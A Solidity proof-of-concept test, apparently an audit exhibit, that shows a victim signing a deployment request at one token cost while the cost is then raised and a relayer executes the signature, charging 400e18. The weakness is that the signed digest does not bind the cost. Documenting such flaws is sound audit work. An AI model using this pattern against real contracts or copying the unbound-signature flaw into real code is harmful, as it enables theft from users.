// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9109_L09b1_r3 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    address constant ATTACKER = address(0xBAD);

    function _setup() private returns (address victim) {
        victim = vm.addr(VICTIM_PK);
        mockToken.mint(victim, 1000e18);
        blueprint.addPaymentAddress(address(mockToken));
        // Cost the victim agrees to when forming the request.
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        address victim = _setup();

        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        // Victim signs a deployment request while the configured cost is 100e18,
        // intending to pay 100e18 via createAgentWithTokenWithSig.
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, "base64Proposal", "https://server"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Cost is raised before the victim's transaction is included.
        blueprint.setCreateAgentTokenCost(address(mockToken), 400e18);

        // Attacker (relayer) executes the victim's signed request; the digest
        // does not bind the cost, so the victim is charged the new 400e18.
        vm.prank(ATTACKER);
        blueprint.createAgentWithTokenWithSig(
            projectId,
            "base64Proposal",
            address(0),
            "https://server",
            address(mockToken),
            sig
        );

        uint256 loss = 400e18;
        _impact("victim_loss_amount", loss);
        _impact("fee_wallet_gain", loss);

        assertEq(mockToken.balanceOf(victim), 1000e18 - loss, "victim overcharged 400e18");
        assertEq(
            mockToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            loss,
            "fee wallet received 400e18"
        );
    }
}
